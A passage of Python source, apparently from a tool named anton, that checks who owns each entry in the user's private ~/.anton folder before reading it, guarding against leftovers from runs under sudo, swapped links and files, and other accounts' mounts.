    as a folder the user linked elsewhere holds its entries there.
    """
    if not _ROOT_LEFTOVERS:
        return False
    if left_unread(path):
        return True
    below = tuple({_anton_dir_key(path) + os.sep, os.path.normcase(os.path.realpath(path)) + os.sep})
    return any(key.startswith(below) and leftover.unread for key, leftover in _ROOT_LEFTOVERS.items())


def root_leftover_refused(*, path: Path) -> PrivateFolderRefused:
    """The refusal for a write that would read an entry `left_unread` names first, such as a key saved into root's ``~/.anton/.env``.

    The entry may be one the user can't read, or root's file that its group
    or others can write, which the user can read but anton doesn't, so the
    message says anton doesn't read it rather than that the user can't. It
    may also be a link an administrator made there, which the checks take as
    root's link (`_resolve_roots_link`), so the message names root or an
    administrator, as the start line does.
    """
    leftover = _ROOT_LEFTOVERS.get(_anton_dir_key(path))
    shown = str(path) if leftover is None else leftover.shown
    return PrivateFolderRefused(
        errno.EACCES,
        f"{shown} belongs to root or an administrator, as running anton with sudo can leave it, and anton doesn't "
        f"read it, so it won't change it either. {OWNERSHIP_ADVICE}",
        str(path),
    )


def _keep_roots_entry(
    *, path: Path, st: os.stat_result, shown: str, in_users_folder: bool, folder: _TreeFolder | None = None
) -> bool:
    """Take an entry root made in ``~/.anton`` that the user can use (`_RootEntry.KEPT`), whose lstat is ``st``, and return whether it was recorded as unread.

    A file of root's in a folder the user owns inside ``~/.anton``
    (``in_users_folder``) is replaced with the user's own copy of the same
    bytes, with the owner's bits and at least 0600 (`cut_extra_names`),
    through the walk's ``folder`` when there is one. The user owns that
    folder, so anton can replace the file, and a writer that adds to it in
    place, such as the first-run flag (`anton.workspace.append_env_flag`)
    or a memory file's lock, then writes to the user's own file instead of
    failing at every start. A file swapped in since ``st`` was read is
    refused (PrivateFolderRefused).

    A folder of root's, and a file in one, are left as they are, since the
    user can't replace them: anton reads them but can't save into them. So
    is a file in a folder a link of the user's leads to outside
    ``~/.anton``, such as ``~/.anton/memory -> ~/notes``, whose files keep
    their inode and mode. They are recorded (`root_leftovers`), and so is a
    file whose copy couldn't be made, such as on a full disk, after a
    warning. The checks don't call this for root's entry they keep on
    another filesystem or mount, such as a folder bind-mounted at
    ``~/.anton/skills`` that the user can list and search
    (`OwnEntryCheck._on_the_folders_mount`, `_TreeWalk._on_the_walks_mount`):
    its names sit outside ``~/.anton`` too, so they leave it as it is, and
    out of `root_leftovers`, whose command would change what the mount
    holds. Root's entry there that they pass over (`_RootEntry.PASSED_OVER`),
    such as a mounted folder the user can't read, is recorded before any
    look at its mount (`_keep_root_leftover`), so the start names it with
    the command. A copy that fails with EACCES or EPERM says the user can't
    read the file after all, whatever its mode and the kernel's first answer
    said, so that file is recorded as unread (`left_unread`), no reader
    takes it, and this returns True: the one-time walk then leaves no
    marker, as for every entry it passes over, so the next start records it
    again. A link of root's is used as it is: the checks take it only while
    where it leads is `_RootLink.KEPT` (`_resolve_roots_link`).
    """
    if stat.S_ISLNK(st.st_mode):
        return False
    unread = False
    if stat.S_ISREG(st.st_mode) and in_users_folder:
        try:
            if folder is None:
                cut_extra_names(path=path, st=st)
            else:
                folder.cut_extra_names(path.name, st=st)
            return False
        except PrivateFolderRefused:
            raise
        except OSError as exc:
            _log.warning(
                "Could not give a file root owns in ~/.anton to the user; it stays root's",
                extra={"event": "root_file_kept", "reason": errno.errorcode.get(exc.errno or 0, "unknown")},
            )
            unread = exc.errno in (errno.EACCES, errno.EPERM)
    _keep_root_leftover(path=path, shown=shown, unread=unread)
    return unread


class _Taken(NamedTuple):
    """How the checks take one entry, by its own lstat (`_Owners.take`)."""

    #: Whether it counts as the user's: the user's own, or root's that the
    #: user can use (`_RootEntry.KEPT`).
    owned: bool
    #: How the checks take it as root's (`_Owners.root_entry`);
    #: `_RootEntry.NOT_ROOT_MADE` for the user's own entry.
    root: _RootEntry


class _Owners:
    """Whether the entries in one folder count as the user's, by anton's owner rule.

    On POSIX an entry's uid must be the user's. On Windows its owner's SID,
    read by handle, must be the user, Administrators or SYSTEM. Where the
    folder's filesystem records no owner (`_keeps_no_owner`,
    `_windows_keeps_no_owner`), or a Windows volume keeps no access lists,
    every entry counts as the user's, since nothing there tells one account's
    entry from another's. Each fact about the folder is read once, when an
    entry first needs it.

    In ``~/.anton`` on macOS and Linux, an entry root made there counts as
    the user's too when the user can use it (`root_entry`), as Windows takes
    an entry Administrators or SYSTEM owns: root can read every file
    already, and running anton with sudo leaves such entries. That holds
    for the entry's own lstat. A link with one name that root or an
    administrator made there is judged by where it leads
    (`_resolve_roots_link`), and its target counts as the user's only by
    that rule; a folder it leads to outside the checked folder counts only
    with everything below it (`_judge_folder_outside`). A project's
    ``.anton`` keeps the strict rule, as cowork-server's walk does.

    ``opened`` is the folder the one-time walk opened at ``folder``
    (`check_private_tree_once`). On POSIX both facts about the folder are
    then read through it, never through ``folder``'s path, which a rename
    while the walk runs can point at another folder.
    """

    def __init__(
        self, *, folder: Path, opened: _TreeFolder | None = None, before_chmod: bool = False
    ) -> None:
        self._folder = folder
        self._opened = opened
        self._acls_kept: bool | None = None
        self._recorded: bool | None = None
        # Until chmod has been attempted, a wide directory proves nothing about
        # mode support. Preserve user data with group bits at a marker name.
        self._modes_kept: bool | None = True if before_chmod else None
        self._user_sid: str | None = None
        self._groups: frozenset[int] | None = None
        self._fuse: frozenset[int] | None = None
        self._real_folder: str | None = None
        self._at_home = _is_home_anton(folder)
        #: The links of root's or an administrator's that `take` kept whose
        #: resolution took an entry in a sticky folder (`_Resolution`): the
        #: one-time walk then leaves no marker, and a later call in the same
        #: process judges each of them again (`check_private_tree_once`).
        self.links_through_sticky: list[Path] = []

    @property
    def at_home(self) -> bool:
        """Whether the folder is the user's ``~/.anton``, on macOS or Linux, where root's entries count as the user's (`root_entry`)."""
        return self._at_home

    def take(self, *, path: Path, st: os.stat_result, shown: str, dir_fd: int | None = None) -> _Taken:
        """How the checks take the entry at ``path``, whose lstat is ``st``.

        The user's own entry counts as the user's (`is_users`), and so does
        one root made in ``~/.anton`` that the user can use (`root_entry`),
        by its own lstat. With ``dir_fd``, the folder that holds the entry,
        `root_entry` reads it by its name there.

        A link with one name that root or an administrator made there is
        then judged by where it leads (`_resolve_roots_link`), and, for a
        folder outside the checked folder, by everything below it: it counts
        as the user's when that is `_RootLink.KEPT`, and is passed over
        (`_RootEntry.PASSED_OVER`) when that is `_RootLink.PASSED_OVER`. For
        `_RootLink.REFUSED` this raises `_roots_link_refused`, naming
        ``shown``. A link gone since ``st`` was read raises
        FileNotFoundError, as an entry gone does. Any other error reading
        where it leads, such as EIO, is raised as it is, and each check
        turns it into a refusal that says to try again.
        """
        if self.is_users(path=path, st=st, shown=shown, follow=False):
            return _Taken(owned=True, root=_RootEntry.NOT_ROOT_MADE)
        root = self.root_entry(st, entry=path if dir_fd is None else path.name, dir_fd=dir_fd)
        if root is _RootEntry.KEPT and stat.S_ISLNK(st.st_mode):
            leads_to = _resolve_roots_link(
                link=path, dir_fd=dir_fd, groups=self._user_groups(), inside=self._inside(), fuse=self.others_fuse()
            )
            if leads_to.taken is _RootLink.REFUSED:
                raise _roots_link_refused(path=path, shown=shown, uid=st.st_uid)
            root = _RootEntry.KEPT if leads_to.taken is _RootLink.KEPT else _RootEntry.PASSED_OVER
            if root is _RootEntry.KEPT and leads_to.through_sticky:
                self.links_through_sticky.append(path)
        return _Taken(owned=root is _RootEntry.KEPT, root=root)

    def root_entry(self, st: os.stat_result, *, entry: Path | str, dir_fd: int | None = None) -> _RootEntry:
        """How the checks take the entry whose lstat is ``st`` when root owns it, in ``~/.anton`` on macOS and Linux (`_RootEntry`).

        A link with one name that an administrator made there
        (`anton.utils.account_directory.is_administrator`) is taken as root's
        link is: `take` judges both by where they lead. Root's files and
        folders keep the uid 0 rule.

        `_RootEntry.NOT_ROOT_MADE` anywhere else, for a process that runs as
        root, which owns every such entry already, and where the folder's
        filesystem records no owner, where a uid of 0 says nothing.

        `_root_made` reads the mode bits. A file or folder they let the user
        use is passed over all the same when the kernel won't let the user
        read it, as an access list on macOS, or a group list other than the
        one `os.getgroups` gives, can make it: ``os.access`` asks the
        kernel, by ``entry``, a path, or a name in the folder ``dir_fd``.
        ``os.access`` answers no for an error too, such as an entry gone
        since its lstat, and passing it over reads nothing from it. It
        follows a link at the name: glibc before 2.33 fails faccessat's
        no-follow flag with EINVAL, which would pass over every entry root
        left, and the lstat already said the entry is a regular file or a
        folder. A link swapped in since then is caught by the copy, which
        opens the file without following a link and compares it with that
        lstat (`_copy_same_file`).
        """
        if not (self._at_home and os.getuid() != 0 and self._made_by_root(st) and self.recorded()):
            return _RootEntry.NOT_ROOT_MADE
        made = _root_made(st, groups=self._user_groups())
        if made is _RootEntry.KEPT and not stat.S_ISLNK(st.st_mode):
            need = os.R_OK | os.X_OK if stat.S_ISDIR(st.st_mode) else os.R_OK
            if not os.access(entry, need, dir_fd=dir_fd):
                return _RootEntry.PASSED_OVER
        return made

    def is_users(self, *, path: Path, st: os.stat_result, shown: str, follow: bool, fd: int | None = None) -> bool:
        """Whether the entry at ``path``, whose lstat, or stat with ``follow``, is ``st``, is the user's own.

        With ``fd``, a descriptor open on the entry, ``st`` is its fstat, and
        Windows reads the owner through that open instead of by ``path``
        (`_opened_owner_sid`), so the answer is about the file the open
        reached. On Windows an owner Windows denies the user reading
        (ERROR_ACCESS_DENIED) raises `_OwnerUnreadable`, naming ``shown``,
        except where the folder's filesystem records no owner, where that
        entry counts as the user's like every other. Any other error reading
        the owner, such as FileNotFoundError for an entry gone since its
        lstat, is raised as it is. A marker counts only by this rule
        (`_holds_own_marker`), never by `root_entry`, as cowork's
        ``isOwnMarker`` reads it.
        """
        if _IS_WINDOWS:
            if not self._volume_keeps_acls():
                return True
            try:
                if fd is None:
                    owner_sid = _windows_owner_sid(path=path, follow=follow)
                else:
                    owner_sid = _opened_owner_sid(fd=fd, path=path)
            except OSError as exc:
                if not _is_access_denied(exc):
                    raise
                if not self.recorded():
                    return True
                raise _OwnerUnreadable(path=path, shown=shown) from exc
            return _owner_is_accepted(owner_sid=owner_sid, user_sid=self._sid()) or not self.recorded()
        return st.st_uid == os.getuid() or not self.recorded()

    def recorded(self) -> bool:
        """Whether the folder's filesystem records which account made an entry."""
        if self._recorded is None:
            opened_fd = None if self._opened is None else self._opened.fd
            if opened_fd is not None:
                self._recorded = not _keeps_no_owner_in(dir_fd=opened_fd)
            else:
                # The folder itself, past a link the user's ~/.anton may be.
                folder = Path(os.path.realpath(self._folder))
                if _IS_WINDOWS:
                    self._recorded = self._volume_keeps_acls() and not _windows_keeps_no_owner(
                        folder=folder, st=os.lstat(folder)
                    )
                else:
                    self._recorded = not _keeps_no_owner(path=folder, st=os.lstat(folder))
        return self._recorded

    def modes_kept(self) -> bool:
        """Whether the folder's filesystem keeps modes: the folder `make_private_dir` pinned still reads 0700.

        With ``opened`` that is the walk's own stat of the folder it opened.
        """
        if self._modes_kept is None:
            if self._opened is not None:
                self._modes_kept = stat.S_IMODE(self._opened.st.st_mode) == PRIVATE_DIR_MODE
            else:
                try:
                    self._modes_kept = stat.S_IMODE(os.stat(self._folder).st_mode) == PRIVATE_DIR_MODE
                except OSError:
                    self._modes_kept = True
        return self._modes_kept

    def _user_groups(self) -> frozenset[int]:
        """`_user_groups`, read once: a walk of a sudo-made venv asks for each of its entries."""
        if self._groups is None:
            self._groups = _user_groups()
        return self._groups

    def others_fuse(self) -> frozenset[int]:
        """`_others_fuse_mounts`, read once for the folder's check."""
        if self._fuse is None:
            self._fuse = _others_fuse_mounts()
        return self._fuse

    def _inside(self) -> str:
        """The folder's real path, read once, outside which a folder a link of root's leads to is judged whole (`_judge_folder_outside`)."""
        if self._real_folder is None:
            self._real_folder = os.path.realpath(self._folder)
        return self._real_folder

    @staticmethod
    def _made_by_root(st: os.stat_result) -> bool:
        """Whether root made the entry whose lstat is ``st``, or an administrator made it and it is a link.

        The account directory is read only for a link of an account other
        than the user and root (`anton.utils.account_directory`).
        """
        if st.st_uid == 0:
            return True
        return stat.S_ISLNK(st.st_mode) and st.st_uid != os.getuid() and is_administrator(st.st_uid)

    def _volume_keeps_acls(self) -> bool:
        if self._acls_kept is None:
            self._acls_kept = _volume_keeps_acls(path=self._folder)
        return self._acls_kept

    def _sid(self) -> str:
        if self._user_sid is None:
            self._user_sid = _require_user_sid(path=self._folder)
        return self._user_sid


class ReadFile(NamedTuple):
    """A file `OwnEntryCheck.read_file` read."""

    #: What it holds.
    data: bytes
    #: The fstat of the open that read it.
    st: os.stat_result
    #: Whether the open reached it through a link at the name, as
    #: `OwnEntryCheck.require` judged the name, rather than at the name itself.
    through_link: bool = False
    #: Whether the mount the open reached it through is read-only
    #: (`_on_read_only_mount`), so ``chmod`` can't change it there.
    on_read_only_mount: bool = False
    #: The fstat of the folder that holds the file the open reached, as the
    #: open held it (`_open_through_its_folder`); None on Windows, where no
    #: folder is held.
    folder_st: os.stat_result | None = None


#: A judgment `OwnEntryCheck.read_file` runs on what it read before it
#: closes the folder that holds the file: it gets the `ReadFile` and a call
#: that says whether the file's group and other write bits count in that
#: folder (`write_bits_count_at`), and raises OSError to refuse the file.
ReadJudge = Callable[[ReadFile, Callable[[], bool]], None]


class _HoldingFolder(NamedTuple):
    """The folder that holds the file `OwnEntryCheck.read_file` opened, as its open reached it (`_open_through_its_folder`)."""

    #: A descriptor open on it for looking names up; None on Windows, where
    #: the file is opened by its path.
    fd: int | None
    #: The path it was opened by, which a warning names.
    path: Path

    def write_bits_count(self, *, device: int) -> bool:
        """`write_bits_count_at` in this folder, for a file on ``device``; True on Windows, which judges no mode bits."""
        return True if self.fd is None else write_bits_count_at(dir_fd=self.fd, folder=self.path, device=device)


def _open_through_its_folder(*, path: Path, link: bool, held: ExitStack) -> tuple[_HoldingFolder, int]:
    """Open the file at ``path`` to read it through the folder that holds it, for `OwnEntryCheck.read_file`; both descriptors close with ``held``.

    For a name that is no link, that folder is the name's own. For a link
    (``link``), it is the folder of the link's real path, which
    `os.path.realpath` resolves before the open, and the file is that
    path's last name. The file is opened there without following a link,
    so the folder returned holds the file the open reached, whatever a name
    on the way leads to once the open is done. A folder the user can search
    but not list opens too (`_O_SEARCH_FOLDER`). On Windows the file is
    opened by its path, following a link, and no folder is held.
    """
    flags = os.O_RDONLY | _O_NONBLOCK | _O_CLOEXEC | _O_BINARY
    if _IS_WINDOWS:
        fd = os.open(path, flags)
        held.callback(os.close, fd)
        return _HoldingFolder(fd=None, path=path.parent), fd
    target = Path(os.path.realpath(path)) if link else path
    folder_fd = os.open(target.parent, _O_SEARCH_FOLDER | _O_DIRECTORY | _O_CLOEXEC)
    held.callback(os.close, folder_fd)
    fd = os.open(target.name, flags | _O_NOFOLLOW, dir_fd=folder_fd)
    held.callback(os.close, fd)
    return _HoldingFolder(fd=folder_fd, path=target.parent), fd


def _on_read_only_mount(fd: int) -> bool:
    """Whether the file open at ``fd`` sits on a mount that is read-only, as ``fstatvfs`` says; False when it can't tell, and on Windows, which has no ``fstatvfs``."""
    try:
        return bool(os.fstatvfs(fd).f_flag & os.ST_RDONLY)
    except (OSError, AttributeError):
        return False


def _same_entry_and_owner(found: os.stat_result, judged: os.stat_result) -> bool:
    """Whether ``found`` and ``judged`` show the same entry, by device and inode, with the same owner's uid.

    The uid tells another account's entry at an inode the judged one freed
    from it. A Windows stat reports uid 0 for every entry, where the owner
    is a SID that `OwnEntryCheck.read_file` reads through its open.
    """
    return os.path.samestat(found, judged) and found.st_uid == judged.st_uid


def _leads_to_a_file(*, path: Path, shown: str) -> bool:
    """Whether the link at ``path``, which `OwnEntryCheck.require` took, leads to a regular file, by a look past it before `OwnEntryCheck.read_file` opens anything; False when it leads nowhere.

    A link of the user's that leads to a folder, a named pipe or a device
    holds nothing to read, as `Path.is_file` says of it, so the read gives
    nothing and opens nothing: opening a named pipe, even without waiting,
    would let its writer through, and closing it unread would leave that
    writer with a broken pipe, as for a pipe a secrets tool serves. The look
    goes where the open's `os.path.realpath` goes after it
    (`_open_through_its_folder`), and decides only that nothing is read: a
    file the open reaches is judged as any other. ELOOP there means the
    link changed since `require` took it, and any other error refuses with
    a message that says to try again.
    """
    try:
        return stat.S_ISREG(os.stat(path).st_mode)
    except (FileNotFoundError, NotADirectoryError):
        return False
    except OSError as exc:
        if exc.errno == errno.ELOOP:
            raise _changed_while_read(path=path, shown=shown) from exc
        raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc


def _changed_while_read(*, path: Path, shown: str) -> CheckUnfinished:
    """Why `OwnEntryCheck.read_file` reads nothing from ``path`` when its open reached another file than the one `OwnEntryCheck.require` judged."""
    return _owner_check_unfinished(path=path, what=shown, cause=OSError(errno.EAGAIN, "it changed while anton read it"))


class OwnEntryCheck:
    """Checks what an earlier run left in a private folder, before anything reads or writes it.

    Making a folder private keeps other accounts from adding to it from then
    on, but not out of what they put there while it was open. For each entry
    `require` checks:

    - one another account owns is refused, with an error that names it;
    - a link is used only when the link and the file it leads to are both the
      user's, so a link the user made to their own file keeps working;
    - a regular file of the user's with a second name is rewritten under one
      name (`cut_extra_names`), unless only the user can have made that name
      (`is_own_hard_link`), and refused (`SecondNameKept`) when it can't be.
      A file in a folder that a link of the user's leads to outside the
      checked folder, such as ``~/.anton/memory -> ~/notes``, is left as it
      is: a link's target outside the folder keeps its inode and mode. So
      is a file on another filesystem or, on Linux, another mount, such as a
      folder from elsewhere bind-mounted at ``~/.anton/skills``
      (`_on_the_folders_mount`). Root's folder or file there that the
      check keeps is neither copied nor recorded (`root_leftovers`), since
      an ownership change would affect what the mount holds, whose names sit
      outside the folder. One it passes over, such as root's mounted folder
      the user can't read, is recorded like any other, below.

    Who counts as the user is `_Owners`' rule: on a filesystem that records no
    owner, the owner comparisons are skipped, for the reason `make_private_dir`
    gives. `check_private_tree_once` applies the same rule to every entry, once.
    On Linux an entry on a FUSE mount another account made
    (`_others_fuse_mounts`) is refused before its owner is taken, when the
    checked folder sits on that mount or the entry is its top, and so is a
    file `read_file` reaches through a link onto one: that account's
    program reports whatever owner and mode it likes.

    In ``~/.anton`` an entry root made there (`_Owners.root_entry`) is taken
    as `_keep_roots_entry` says when the user can use it, and passed over
    when the user can't read it or, for a file, when its group or others
    can write it: `require` then returns False, records it (`left_unread`),
    and `is_folder` lists nothing in it. So is root's file whose copy the
    kernel refused (`_keep_roots_entry`). A link with one
    name that root or an administrator made there is judged by where it
    leads instead of by the user's link rule (`_resolve_roots_link`): it is
    used when that is `_RootLink.KEPT`, passed over and recorded when that
    is `_RootLink.PASSED_OVER`, and refused (`_roots_link_refused`) when
    that is `_RootLink.REFUSED`. Such a link to a folder outside the checked
    folder, such as ``~/.anton/skills -> /opt/skills``, is kept only with
    everything below it (`_judge_folder_outside`), so an entry `require`
    reaches through it there passes without another check: nothing there is
    copied or recorded. Root's or an administrator's link with a second name is refused as
    the walk refuses it, with the message that says to delete that name and
    change no owner (`_another_account`).

    Without ``cut_names`` a file with a second name is left as it is. That is
    for a folder anton uses as it is because it couldn't make it private, such
    as one on a read-only filesystem: no one can write such a file, so its
    other name sees nothing new. A file of root's is left as it is too.

    `read_file` checks a file and reads it through one open that reaches
    the file the check judged, for a reader that must not open the name a
    second time, such as the settings' ``.env`` chain.
    """

    def __init__(self, *, folder: Path, shown_from: Path, cut_names: bool = True) -> None:
        self._folder = folder
        self._shown_from = shown_from
        self._cut_names = cut_names
        self._owners = _Owners(folder=folder)
        #: The entries `require` passed over (`_RootEntry.PASSED_OVER`), and
        #: root's files whose copy the kernel refused (`_keep_roots_entry`):
        #: nothing may read them, and `is_folder` lists nothing in them.
        self._passed_over: set[Path] = set()
        #: The links of root's or an administrator's that `require` took (`_RootLink.KEPT`).
        self._roots_links: set[Path] = set()
        #: The checked folder's device and Linux mount ID (`_on_the_folders_mount`), read once.
        self._folder_mount: tuple[int, str | None] | None = None
        #: The lstat each `require` judged its entry by, for `read_file`.
        self._judged: dict[Path, os.stat_result] = {}

    def require(self, path: Path) -> bool:
        """Check the entry at ``path``; nothing at the name passes.

        Returns False when the entry is root's in ``~/.anton`` and the check
        passes it over (`_RootEntry.PASSED_OVER`): the user can't read it,
        it is a file its group or others can write, or it is a link of
        root's or an administrator's that leads nowhere anton takes. It
        returns False too for root's file whose copy the kernel refused
        (`_keep_roots_entry`). Nothing may read such an entry. True
        otherwise, nothing at the name included, and so is an entry outside
        the checked folder that a link of root's kept with everything below
        it leads to (`_judge_folder_outside`).

        Any error reading the entry or its owner other than its being gone,
        such as EIO, refuses the folder with a message that says to try again
        (`_owner_check_unfinished`), as the one-time walk does, and so does
        any such error reading where a link of root's leads.
        """
        shown = os.path.relpath(path, self._shown_from)
        self._judged.pop(path, None)
        if self._through_roots_link(path) and not self._inside_folder(path.parent):
            # Outside the folder, through a link of root's that was kept with
            # everything below it (`_judge_folder_outside`).
            return True
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            return True
        except OSError as exc:
            raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc
        self._judged[path] = st
        try:
            on_others_fuse = self._sits_on_others_fuse(path=path, st=st)
        except OSError as exc:
            raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc
        if on_others_fuse:
            raise _others_fuse_refused(path=path, shown=shown)
        try:
            owned, root_entry = self._owners.take(path=path, st=st, shown=shown)
        except FileNotFoundError:
            # Gone since the lstat, as Windows' owner read can find.
            return True
        except PrivateFolderRefused:
            raise
        except OSError as exc:
            raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc
        if root_entry is _RootEntry.PASSED_OVER:
            _keep_root_leftover(path=path, shown=shown, unread=True)
            self._passed_over.add(path)
            return False
        if stat.S_ISLNK(st.st_mode) or _is_name_surrogate(st):
            if root_entry is _RootEntry.KEPT:
                # Root's or an administrator's, and where it leads is kept (`_Owners.take`).
                self._roots_links.add(path)
                _note_roots_link_out(path=path, shown=shown)
                return True
            if not owned and self._owners.at_home and is_administrator(st.st_uid):
                # Root's or an administrator's link that the root rule doesn't
                # take, which has a second name: the walk's refusal, which says to
                # delete that name, with sudo when it sits in a folder of root's,
                # and never to change the link's owner, which would change it at
                # every name.
                raise PrivateFolderRefused(
                    errno.EACCES,
                    _another_account(shown, uid=st.st_uid, at_home=True, other_names=_has_other_names(st)),
                    str(path),
                )
            if not (owned and self._owns_target(path=path, shown=shown)):
                raise _link_not_confirmed(path=path, shown=shown)
            return True
        if not owned:
            # A Windows lstat reports uid 0 for every file; the owner there is a SID.
            uid = None if _IS_WINDOWS else st.st_uid
            raise PrivateFolderRefused(
                errno.EACCES,
                _another_account(shown, uid=uid, at_home=self._owners.at_home, other_names=_has_other_names(st)),
                str(path),
            )
        if root_entry is _RootEntry.KEPT:
            if self._cut_names:
                try:
                    on_the_folders_mount = self._on_the_folders_mount(path=path, st=st)
                    in_users_folder = (
                        on_the_folders_mount
                        and os.stat(path.parent).st_uid == os.getuid()
                        and self._inside_folder(path.parent)
                    )
                except OSError as exc:
                    raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc
                if not on_the_folders_mount:
                    # Such as root's folder bind-mounted at ~/.anton/skills, or a
                    # file in one: left as it is, and out of root_leftovers, since
                    # the command would change what the mount holds, whose names
                    # sit outside ~/.anton.
                    return True
                if _keep_roots_entry(path=path, st=st, shown=shown, in_users_folder=in_users_folder):
                    # The kernel refused the copy: unread, as an entry passed over is.
                    self._passed_over.add(path)
                    return False
            return True
        if (
            self._cut_names
            and stat.S_ISREG(st.st_mode)
            and st.st_nlink > 1
            and not is_own_hard_link(st)
            and self._inside_folder(path.parent)
        ):
            try:
                on_the_folders_mount = self._on_the_folders_mount(path=path, st=st)
            except OSError as exc:
                raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc
            if on_the_folders_mount:
                _give_single_name(path=path, st=st, shown=shown)
        return True

    def read_file(self, path: Path, *, judge: ReadJudge | None = None) -> ReadFile | None:
        """`require` for ``path``, then the file's bytes, read through one open that reaches the file `require` judged.

        None when nothing is at the name, which `require` passes, when the
        file is gone by the time it is opened, when a link `require` took
        leads to no regular file (`_leads_to_a_file`), and when `require`
        passes the entry over (`_RootEntry.PASSED_OVER`): nothing may read
        it.

        The file is opened through the folder that holds it, without
        following a link (`_open_through_its_folder`). For a name that was no
        link, that is the name's own folder, and the open must reach the
        file `require`'s lstat described, by device and inode and with the
        same owner's uid (`_same_entry_and_owner`), so the owner rule
        `require` applied to that lstat holds for the bytes read: another
        account's file made at an inode the user's file freed, as ext4
        allows at once, has another owner. On Windows the open's own owner
        is read too (`_Owners.is_users`). For a link `require` took, it is
        the folder of the link's real path. The link must still be that
        link, by device, inode and owner, once the open returns, and the
        file opened must be the user's own, or, for a link of root's or an
        administrator's, a file `_link_end_taken` keeps, judged by the
        open's fstat. Anything else, such as a file another account renamed
        over the name since `require` looked, and a name that is no regular
        file once opened, such as a named pipe, whose open doesn't wait for
        a writer, refuses with a message that says to try again
        (`_owner_check_unfinished`), as does any other error opening or
        reading it.

        A file whose uid isn't the user's, which the owner rule took only
        because the checked folder records no owner, counts only when the
        folder the open held records none either
        (`_owner_rule_holds_where_held`); otherwise it is refused as
        another account's.

        ``judge``, when given, runs on what was read before the folder that
        holds the file is closed (`ReadJudge`), so every judgment it makes
        is of the file the open reached and the folder that holds it: the
        fstat, whether a link led there (`ReadFile.through_link`), the
        folder's own fstat (`ReadFile.folder_st`), and the write-bit test,
        which runs in that folder. None of them asks a name
        again after the read, so a folder another account swaps in on a
        link's way once the open is done changes nothing. What it raises is
        raised as it is when it is a PrivateFolderRefused.

        `anton.config.settings` reads each ``.env`` of its chain this way and
        hands the settings what it read, so a file renamed over the name
        after the check is never read without it.
        """
        if not self.require(path):
            return None
        named = self._judged.get(path)
        if named is None:
            return None
        shown = os.path.relpath(path, self._shown_from)
        link = stat.S_ISLNK(named.st_mode) or _is_name_surrogate(named)
        if link and not _leads_to_a_file(path=path, shown=shown):
            return None
        with ExitStack() as held:
            try:
                folder, fd = _open_through_its_folder(path=path, link=link, held=held)
            except (FileNotFoundError, NotADirectoryError):
                return None
            except OSError as exc:
                if exc.errno == errno.ELOOP:
                    # A link where the open follows none: at a name that was
                    # none when `require` looked, or at a link's real path,
                    # which changed since it was resolved.
                    raise _changed_while_read(path=path, shown=shown) from exc
                raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc
            try:
                opened = os.fstat(fd)
                if not (
                    stat.S_ISREG(opened.st_mode)
                    and self._opened_the_judged_file(path=path, named=named, opened=opened, fd=fd, shown=shown)
                ):
                    raise _changed_while_read(path=path, shown=shown)
                if opened.st_dev in self._owners.others_fuse():
                    # A link `require` took that leads onto such a mount.
                    raise _others_fuse_refused(path=path, shown=shown)
                if not self._owner_rule_holds_where_held(folder=folder, opened=opened):
                    raise PrivateFolderRefused(
                        errno.EACCES,
                        _another_account(
                            shown, uid=opened.st_uid, at_home=self._owners.at_home, other_names=_has_other_names(opened)
                        ),
                        str(path),
                    )
                chunks: list[bytes] = []
                while chunk := os.read(fd, 1 << 16):
                    chunks.append(chunk)
                read = ReadFile(
                    data=b"".join(chunks),
                    st=opened,
                    through_link=link,
                    on_read_only_mount=_on_read_only_mount(fd),
                    folder_st=None if folder.fd is None else os.fstat(folder.fd),
                )
                if judge is not None:
                    judge(read, functools.partial(folder.write_bits_count, device=opened.st_dev))
                return read
            except PrivateFolderRefused:
                raise
            except OSError as exc:
                raise _owner_check_unfinished(path=path, what=shown, cause=exc) from exc

    def _owner_rule_holds_where_held(self, *, folder: _HoldingFolder, opened: os.stat_result) -> bool:
        """Whether the owner rule's answer for the file `read_file` opened, whose fstat is ``opened``, holds in the folder its open held (``folder``).

        The rule takes another uid as the user's only where the checked
        folder's filesystem records no owner (`_Owners.recorded`), which it
        tells by a probe file made in that folder by its name. Another account
        that swaps a name on that way, for the probe alone, onto a filesystem
        that reports its own uid for every new file, as its FUSE mount can,
        would make its own file the user's. So such a file counts only when a
        probe made in the folder the open held records no owner either
        (`_keeps_no_owner_in`). The user's own file, and the rule's answer on a
        filesystem that records owners, need nothing more. Windows reads the
        owner through the open itself (`_opened_the_judged_file`).
        """
        if folder.fd is None or opened.st_uid == os.getuid() or self._owners.recorded():
            return True
        return _keeps_no_owner_in(dir_fd=folder.fd)

    def _opened_the_judged_file(
        self, *, path: Path, named: os.stat_result, opened: os.stat_result, fd: int, shown: str
    ) -> bool:
        """Whether the file open at ``fd``, whose fstat is ``opened``, is the one `require` judged at ``path`` by its lstat ``named`` (`read_file`).

        A device and inode alone don't tell: Linux filesystems such as ext4
        give a freed inode to the next new file at once, so another account
        that removes the user's file can make its own at the same inode. Its
        owner then differs, so the owner must be the one `require` judged too.
        """
        if not (stat.S_ISLNK(named.st_mode) or _is_name_surrogate(named)):
            if not _same_entry_and_owner(opened, named):
                return False
            return not _IS_WINDOWS or self._owners.is_users(path=path, st=opened, shown=shown, follow=True, fd=fd)
        if not _same_entry_and_owner(os.lstat(path), named):
            return False
        if self._owners.is_users(path=path, st=opened, shown=shown, follow=True, fd=fd):
            return True
        return path in self._roots_links and (
            _link_end_taken(_LinkEnd(path=str(path), st=opened), groups=_user_groups(), opened=True) is _RootLink.KEPT
        )

    def _inside_folder(self, path: Path) -> bool:
        """Whether ``path`` is the checked folder or one below it, past every link, as a named folder the user linked elsewhere is not."""
        real = Path(os.path.realpath(path))
        return real.is_relative_to(os.path.realpath(self._folder))

    def _on_the_folders_mount(self, *, path: Path, st: os.stat_result) -> bool:
        """Whether the entry at ``path``, whose lstat is ``st``, sits on the checked folder's own filesystem and mount.

        A folder another filesystem is mounted on in the checked folder has
        another device. A bind mount of a folder from elsewhere, such as
        ``~/.anton/skills``, keeps the device of the filesystem it comes
        from, so on Linux its mount ID is compared too (`_path_mount`). A
        file there has a name outside the checked folder, which a copy or a
        cut would change, so `require` leaves such a file as it is, and
